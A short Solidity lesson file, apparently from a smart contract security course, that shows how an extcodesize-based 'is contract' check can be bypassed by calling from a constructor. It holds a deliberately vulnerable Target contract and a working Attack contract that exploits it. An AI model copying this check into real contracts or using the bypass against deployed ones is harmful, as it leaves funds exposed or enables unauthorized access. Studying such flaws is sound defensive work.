// SPDX-License-Identifier: MIT
// Concept: Bypassing extcodesize check via constructor call.
// Description: extcodesize returns 0 during a contract's constructor execution,
//              so the isContract check can be bypassed.
// Lesson: HackQuest - Security - Contract Account Check

pragma solidity ^0.8.18;

contract Target {
    bool public pwned = false;

    function isContract(address account) public view returns (bool) {
        uint size;
        assembly {
            size := extcodesize(account)
        }
        return size > 0;
    }

    // VULNERABLE: extcodesize == 0 during attacker's constructor.
    function protected() external {
        require(!isContract(msg.sender), "no contract allowed");
        pwned = true;
    }
}

/// @notice Bypasses the check because extcodesize is 0 during constructor.
contract Attack {
    constructor(address _target) {
        Target(_target).protected();
    }
}
